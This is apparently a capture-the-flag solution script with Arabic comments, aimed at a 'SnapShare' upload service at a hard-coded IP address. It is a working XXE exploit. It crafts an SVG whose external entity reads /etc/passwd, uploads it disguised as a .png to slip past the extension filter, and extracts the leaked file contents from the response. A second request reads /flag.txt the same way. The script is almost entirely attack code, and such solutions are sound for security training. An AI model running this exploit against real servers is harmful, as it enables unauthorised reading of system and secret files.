#!/usr/bin/env bash
# SnapShare - File Upload -> XXE
# رفع SVG يحوي كيانًا خارجيًا (XXE) باسم ملف بامتداد .png لتجاوز فلتر الامتداد،
# فيُعيد المحلّل محتوى الملف داخل حقل "Title".
set -e
BASE="http://18.185.109.103:8005"

# 1) إثبات XXE بقراءة /etc/passwd (اختياري)
cat > passwd.svg <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><title>&xxe;</title></svg>
EOF
echo "[*] /etc/passwd:"
curl -s -F "photo=@passwd.svg;filename=pic.png;type=image/png" "$BASE/analyze" \
  | sed -n 's#.*meta-title">\(.*\)</td>.*#\1#p' | head

# 2) قراءة العلم من /flag.txt (xxe.svg يشير إليه)
echo "[*] /flag.txt:"
curl -s -F "photo=@xxe.svg;filename=pic.png;type=image/png" "$BASE/analyze" \
  | sed -n 's#.*meta-title">\(.*\)</td>.*#\1#p'
